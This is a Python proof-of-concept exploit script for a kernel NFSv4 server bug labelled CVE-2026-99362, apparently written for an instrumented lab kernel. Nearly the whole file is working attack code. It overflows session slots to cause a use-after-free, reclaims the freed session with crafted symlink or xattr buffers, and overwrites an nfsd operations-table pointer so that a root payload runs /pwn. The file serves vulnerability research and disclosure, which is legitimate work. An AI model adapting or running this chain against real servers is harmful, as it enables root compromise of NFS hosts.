#!/usr/bin/env python3
"""
NFS2ROOT (CVE-2026-99362) -- LAB RCE demo.

Chain (all over NFSv4.1/4.2, plus lab instrumentation):
  1. CREATE_SESSION A (source) and T (target); the instrumented kernel prints
     their session/client/slot addresses to the serial console.
  2. Overflow A0 -> A1 with a crafted slot that sets
     svc_cred.cr_principal = session T.  A normal SEQUENCE on A1 then runs
     free_svc_cred() and kfree()s the real session T (UAF).
  3. Reclaim T's 192-byte session object with the 192-byte temporary buffer
     that the CREATE(NF4LNK) decoder allocates for the symlink data
     (svcxdr_dupstr -> kmalloc(8 + 183 + 1)).  The fake session points
     se_slots[0] at nfsd4_ops[65].op_release - 103, so the vulnerable store
     writes the request tag (a kernel function pointer) into the ops table.
  4. A COMPOUND with opnum 65 (OP_LAYOUTSTATS, unused ops entry, notsupp
     decoder) reaches nfsd4_encode_operation()'s release path and calls the
     overwritten op_release, i.e. the lab payload function nfs2root_lab_release().
  5. The payload functions calls the real usermodehelper API, which executes
     /pwn as root; /pwn prints id/hostname and NFS2ROOT-RCE-OK to the console.

The kernel build (lab/build-instrumented-kernel.sh) deliberately contains:
  - pr_info of session addresses and of the reply-cache store
  - /pwn payload strings plus the nfs2root_lab_release() payload function
  - no KASLR, relaxed SLUB, no KASAN
The kernel is booted with rodata=off because arm64 forces STRICT_KERNEL_RWX=y
(the lab target must be able to write its (normally read-only) ops table).
This is a lab-only PoC; it does not target external hosts.
"""

import argparse
import os
import re
import struct
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import nfs2root_poc as base       # noqa: E402
import nfs2root_exploit as ex     # noqa: E402

OPS_ENTRY_SIZE = 56
OPS_OPNUM = 65                    # OP_LAYOUTSTATS: zero ops entry, dec=notsupp
OP_CREATE = 6                     # NFSv4 OP_CREATE (8 is DELEGRETURN!)
NF4LNK = 5
OP_SETXATTR = 73                  # alternative 192-byte tmpbuf primitive
MAXRESP = 136                     # session A maxresp_cached -> 128-byte slots
TAG_LEN = 100
OOB_OFF = 25                      # tag[25] == first byte after slot A0
FAKE_MAXRESP = 44                 # fake session cache limit (36 + taglen 8)
FAKE_LINK_LEN = 183               # 8 + 183 + 1 == 192 -> kmalloc-192
FAKE_CREATES = 7                  # link allocations per fake request
TRIGGER_MINOR = 2                 # opnum 65 is only in range for 4.2


def p32(n):
    return struct.pack("<I", n & 0xFFFFFFFF)


def p64(n):
    return struct.pack("<Q", n & 0xFFFFFFFFFFFFFFFF)


def sym(sysmap, name):
    with open(sysmap, "r", encoding="utf-8", errors="replace") as f:
        for line in f:
            p = line.split()
            if len(p) >= 3 and p[2] == name:
                return int(p[0], 16)
    raise KeyError(f"{name} not found in {sysmap}")


def parse_serial(path):
    pat = re.compile(
        r"NFS2ROOT-LAB session=([0-9a-f]+) client=([0-9a-f]+) "
        r"slot0=([0-9a-f]+) slot1=([0-9a-f]+) sid=([0-9a-f]{32})")
    out = []
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            for line in f:
                m = pat.search(line)
                if m:
                    out.append({
                        "session": int(m.group(1), 16),
                        "client": int(m.group(2), 16),
                        "slot0": int(m.group(3), 16),
                        "slot1": int(m.group(4), 16),
                        "sid": bytes.fromhex(m.group(5)),
                        "line": line.strip(),
                    })
    except FileNotFoundError:
        pass
    return out


def wait_serial(path, wanted_sids, timeout=10.0):
    wanted = set(wanted_sids)
    deadline = time.time() + timeout
    while time.time() < deadline:
        found = {e["sid"]: e for e in parse_serial(path) if e["sid"] in wanted}
        if len(found) == len(wanted):
            return found
        time.sleep(0.1)
    raise TimeoutError(
        f"session address lines for {len(wanted)} sessions not found in {path}")


def read_serial(path):
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            return f.read()
    except FileNotFoundError:
        return ""


def seq_op(sessionid, seqid, slotid, cachethis):
    return (
        base.u32(base.OP_SEQUENCE) + sessionid
        + base.u32(seqid) + base.u32(slotid)
        + base.u32(0) + base.u32(1 if cachethis else 0)
    )


def overflow_tag_for_free(target_session):
    """75-byte fake slot that makes free_svc_cred() kfree(target_session)."""
    b = bytearray(75)
    b[0:4] = p32(1)          # sl_seqid: normal path uses seqid = 2
    b[4:8] = p32(0)          # sl_status
    b[8:12] = p32(0)         # cr_uid
    b[12:16] = p32(0)        # cr_gid
    b[16:24] = p64(0)        # cr_group_info
    b[24:28] = p32(0)        # cr_flavor
    b[28:32] = p32(0)        # padding
    b[32:40] = p64(0)        # cr_raw_principal
    b[40:48] = p64(target_session)   # cr_principal -> kfree()
    b[48:56] = p64(0)        # cr_targ_princ
    b[56:64] = p64(0)        # cr_gss_mech
    b[64:68] = p32(0)        # sl_datalen (store overwrites)
    b[68:70] = struct.pack("<H", 1)  # sl_opcnt
    b[70] = 0                # sl_flags
    return ex.build_overflow_tag(bytes(b), TAG_LEN, OOB_OFF)


def fake_session_data(sess_addr, client_addr, sid, fake_slot_ptr, maxops):
    """Session contents; the tmpbuf data starts 8 bytes into the object."""
    d = bytearray(184)
    # se_hash 8..23, se_perclnt 24..39, se_flags 40..43: zeros
    d[40:48] = p64(client_addr)          # se_client
    d[48:64] = sid                       # se_sessionid
    # se_fchannel at 72..103 -> data 64..95
    d[64:68] = p32(0)                    # headerpadsz
    d[68:72] = p32(4096)                 # maxreq_sz
    d[72:76] = p32(4096)                 # maxresp_sz
    d[76:80] = p32(FAKE_MAXRESP)         # maxresp_cached
    d[80:84] = p32(maxops)               # maxops
    d[84:88] = p32(2)                    # maxreqs
    d[88:92] = p32(0)                    # nr_rdma_attrs
    d[92:96] = p32(0)                    # rdma_attrs
    # se_bchannel 104..135 -> 96..127: zeros
    # se_cb_sec 136..147 -> 128..139: zeros
    d[144:152] = p64(sess_addr + 152)    # se_conns.next
    d[152:160] = p64(sess_addr + 152)    # se_conns.prev
    d[168:176] = p64(fake_slot_ptr)      # se_slots[0]
    d[176:184] = p64(0)                  # se_slots[1]
    return bytes(d)


def create_link_op(payload):
    """OP_CREATE(NF4LNK) whose symlink data is a 192-byte tmpbuf."""
    assert len(payload) == FAKE_LINK_LEN
    op = base.u32(OP_CREATE) + base.u32(NF4LNK) + base.xdr_opaque(payload)
    op += base.xdr_opaque(b"a")          # component4 name
    op += base.u32(3) + base.u32(0) * 3  # bitmap4: 3 zero words
    op += base.u32(0)                    # attrlist4 length
    return op


def create_setxattr_op(payload):
    """OP_SETXATTR whose value is a 192-byte tmpbuf (binary-safe)."""
    assert len(payload) == FAKE_LINK_LEN
    op = base.u32(OP_SETXATTR) + base.u32(0)   # flags: NFS4_SETXATTR4_...
    op += base.xdr_opaque(b"a")                # name, no NUL bytes
    op += base.xdr_opaque(payload)             # value
    return op


def main():
    ap = argparse.ArgumentParser(description="NFS2ROOT lab RCE demo")
    ap.add_argument("host", nargs="?", default="127.0.0.1")
    ap.add_argument("port", nargs="?", type=int, default=12049)
    ap.add_argument("--sysmap", required=True)
    ap.add_argument("--serial", required=True)
    ap.add_argument("--allow-private", action="store_true")
    ap.add_argument("--verbose", action="store_true")
    ap.add_argument("--attempts", type=int, default=10,
                    help="fake-session/trigger rounds (heap reclaim attempts)")
    ap.add_argument("--creates", type=int, default=FAKE_CREATES,
                    help="CREATE link allocations per fake request")
    ap.add_argument("--diag-free", type=int, default=0, metavar="N",
                    help="after freeing T, create N sessions and report "
                         "whether any reuses T's kmalloc-192 address")
    ap.add_argument("--primitive", choices=("lnk", "setxattr"), default="lnk",
                    help="192-byte controlled-data tmpbuf primitive")
    args = ap.parse_args()
    base.check_target(args.host, args.allow_private)

    ops_base = sym(args.sysmap, "nfsd4_ops")
    wrapper = sym(args.sysmap, "nfs2root_lab_release")
    entry = ops_base + OPS_OPNUM * OPS_ENTRY_SIZE
    fake_slot_ptr = entry + 8 - 103      # store destination -> op_release
    ncreates = max(1, min(args.creates, 15))
    maxops = ncreates + 1

    print(f"[*] nfsd4_ops        = 0x{ops_base:016x}")
    print(f"[*] ops[65]          = 0x{entry:016x}")
    print(f"[*] fake slot ptr    = 0x{fake_slot_ptr:016x}")
    print(f"[*] payload function = 0x{wrapper:016x}")
    print(f"[*] {args.primitive} allocations = {ncreates} per fake request")

    rpc = base.NfsClient(args.host, args.port, timeout=20.0,
                         verbose=args.verbose)
    try:
        owner = b"nfs2root-rce-" + os.urandom(6).hex().encode()
        clientid, ex_seqid, _ = base.exchange_id(rpc, owner)
        print(f"[+] EXCHANGE_ID clientid=0x{clientid:016x}")

        sid_a, _, _, fore_a, _ = ex.create_session(
            rpc, clientid, ex_seqid, MAXRESP, 4096, 2)
        sid_t, _, _, fore_t, _ = ex.create_session(
            rpc, clientid, ex_seqid + 1, MAXRESP, 4096, 2)
        print(f"[+] session A sid={sid_a.hex()} maxreqs={fore_a['maxreqs']}")
        print(f"[+] session T sid={sid_t.hex()} maxreqs={fore_t['maxreqs']}")

        infos = wait_serial(args.serial, [sid_a, sid_t], timeout=10.0)
        a = infos[sid_a]
        t = infos[sid_t]
        print(f"[+] A: session=0x{a['session']:016x} client=0x{a['client']:016x} "
              f"slots=0x{a['slot0']:016x},0x{a['slot1']:016x}")
        print(f"[+] T: session=0x{t['session']:016x} client=0x{t['client']:016x} "
              f"slots=0x{t['slot0']:016x},0x{t['slot1']:016x}")
        if a["client"] != t["client"]:
            print("[!] warning: sessions belong to different clients")
        if a["slot1"] != a["slot0"] + 0x80:
            print("[!] warning: session A slots are not adjacent "
                  f"(delta=0x{a['slot1'] - a['slot0']:x})")
        client_addr = t["client"]
        target_session = t["session"]
        if a["slot1"] != a["slot0"] + 0x80:
            print("[!] A0 does not overflow into A1; expecting failure")

        # --- 1) overflow A0 -> A1 with cr_principal = target session ---
        tag = overflow_tag_for_free(target_session)
        args_ov = (base.xdr_opaque(tag) + base.u32(1) + base.u32(1)
                   + seq_op(sid_a, 1, 0, 1))
        print("[*] overflow A0 -> A1 (free primed)")
        try:
            rpc.rpc(base.PROC_COMPOUND, args_ov)
        except Exception as e:       # noqa: BLE001 - malformed reply expected
            if args.verbose:
                print(f"    overflow reply: {e}")

        # normal SEQUENCE on A1 -> store_cache_entry -> free_svc_cred ->
        # kfree(target_session)
        print("[*] triggering arbitrary free of session T")
        try:
            st, _, res = rpc.compound(1, b"", [seq_op(sid_a, 2, 1, 0)])
            print(f"    free trigger: compound=0x{st:x} "
                  f"results={[(r[0], r[1]) for r in res]}")
        except Exception as e:       # noqa: BLE001
            print(f"    free trigger reply: {e}")

        if args.diag_free:
            print(f"[*] diag: creating {args.diag_free} sessions after the free")
            diag_sids = []
            for i in range(args.diag_free):
                try:
                    sid_u, _, _, _, _ = ex.create_session(
                        rpc, clientid, ex_seqid + 2 + i, MAXRESP, 4096, 2)
                    diag_sids.append(sid_u)
                except Exception as e:   # noqa: BLE001
                    print(f"    diag create {i}: {e}")
                    break
            try:
                infos_u = wait_serial(args.serial, diag_sids, timeout=10.0)
            except TimeoutError as exc:
                print(f"    {exc}")
                wanted = set(diag_sids)
                infos_u = {ent["sid"]: ent for ent in parse_serial(args.serial)
                           if ent["sid"] in wanted}
            for i, sid_u in enumerate(diag_sids):
                u = infos_u.get(sid_u)
                if not u:
                    print(f"    U{i}: no serial line for {sid_u.hex()}")
                    continue
                delta = u["session"] - target_session
                print(f"    U{i}: session=0x{u['session']:016x} "
                      f"delta_from_T={delta:+#x}")
            return 0

        # --- 2) fake session -> overwrite nfsd4_ops[65].op_release ------
        fake = fake_session_data(target_session, client_addr, sid_t,
                                 fake_slot_ptr, maxops)
        link = fake[:FAKE_LINK_LEN]
        assert len(link) == 192 - 8 - 1
        print("[*] fake session (tmpbuf reclaim + ops[65].op_release write)")

        proof = False
        text = ""
        make_op = create_link_op if args.primitive == "lnk" else create_setxattr_op
        for attempt in range(1, args.attempts + 1):
            ops = seq_op(sid_t, 1, 0, 1)
            for _ in range(ncreates):
                ops += make_op(link)
            fake_req = (base.xdr_opaque(p64(wrapper)) + base.u32(2)
                        + base.u32(1 + ncreates) + ops)
            try:
                rpc.rpc(base.PROC_COMPOUND, fake_req)
            except Exception as e:   # noqa: BLE001
                if args.verbose:
                    print(f"    fake request reply: {e}")
            time.sleep(0.05)

            trigger = (base.xdr_opaque(b"") + base.u32(TRIGGER_MINOR)
                       + base.u32(1) + base.u32(OPS_OPNUM))
            try:
                rpc.rpc(base.PROC_COMPOUND, trigger)
            except Exception as e:   # noqa: BLE001
                if args.verbose:
                    print(f"    trigger reply: {e}")

            # Wait briefly for the lab payload to announce itself, then
            # longer for /pwn to finish (only if the release path was hit).
            release_seen = False
            deadline = time.time() + 1.5
            while time.time() < deadline:
                text = read_serial(args.serial)
                if "NFS2ROOT-RCE-OK" in text:
                    proof = True
                    break
                if "NFS2ROOT-LAB release" in text:
                    release_seen = True
                    break
                time.sleep(0.1)
            if proof:
                break
            if release_seen:
                deadline = time.time() + 8.0
                while time.time() < deadline:
                    text = read_serial(args.serial)
                    if "NFS2ROOT-RCE-OK" in text:
                        proof = True
                        break
                    time.sleep(0.2)
                if proof:
                    break
                print(f"    attempt {attempt}: payload ran but no /pwn marker")
            else:
                print(f"    attempt {attempt}: ops table not overwritten yet")

        text = read_serial(args.serial)
        if proof:
            print("[+] RCE PROOF FOUND:")
            for line in text.splitlines():
                if ("NFS2ROOT-RCE-OK" in line or "uid=" in line
                        or "NFS2ROOT-LAB release" in line
                        or "NFS2ROOT-LAB umh ret" in line
                        or "NFS2ROOT-LAB store" in line):
                    print("    " + line)
            return 0
        print("[!] no NFS2ROOT-RCE-OK marker; serial tail:")
        for line in text.splitlines()[-50:]:
            print("    " + line)
        return 1
    finally:
        rpc.close()


if __name__ == "__main__":
    sys.exit(main())
